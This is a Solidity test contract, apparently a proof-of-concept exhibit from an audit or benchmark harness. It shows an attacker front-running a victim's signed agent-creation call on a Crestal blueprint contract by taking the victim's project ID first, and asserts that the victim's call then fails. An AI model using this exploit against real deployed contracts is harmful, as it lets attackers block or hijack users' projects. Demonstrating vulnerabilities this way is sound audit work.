// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_225_L09_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    string constant PROPOSAL = "base64Proposal";
    string constant URL = "https://app.crestal.network";

    function _sign(bytes32 pid) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROPOSAL, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _callData(bytes32 pid, address worker, bytes memory sig) internal view returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
            pid,
            PROPOSAL,
            worker,
            URL,
            address(mockToken),
            sig
        );
    }

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        _setup();

        address signer = vm.addr(PK);
        address attacker = address(0xA77AC);
        address maliciousWorker = address(0xBEEF);

        bytes32 pidBefore = keccak256("before-project");
        bytes32 pidVictim = keccak256("victim-project");

        bytes memory dataBefore = _callData(pidBefore, address(0), _sign(pidBefore));
        vm.startPrank(signer);
        bool okBefore = _probe("victimCreateAgentWithSig", address(blueprint), dataBefore);
        vm.stopPrank();
        assertTrue(okBefore, "legitimate signed create failed before attack");

        vm.prank(attacker);
        blueprint.createAgentWithToken(pidVictim, PROPOSAL, maliciousWorker, URL, address(mockToken));
        assertEq(blueprint.getLatestUserProjectID(attacker), pidVictim, "attacker did not occupy projectId");

        bytes memory dataAfter = _callData(pidVictim, address(0), _sign(pidVictim));
        vm.startPrank(signer);
        bool okAfter = _probe("victimCreateAgentWithSig", address(blueprint), dataAfter);
        vm.stopPrank();
        assertFalse(okAfter, "victim signed create still succeeded after front-run");
    }
}
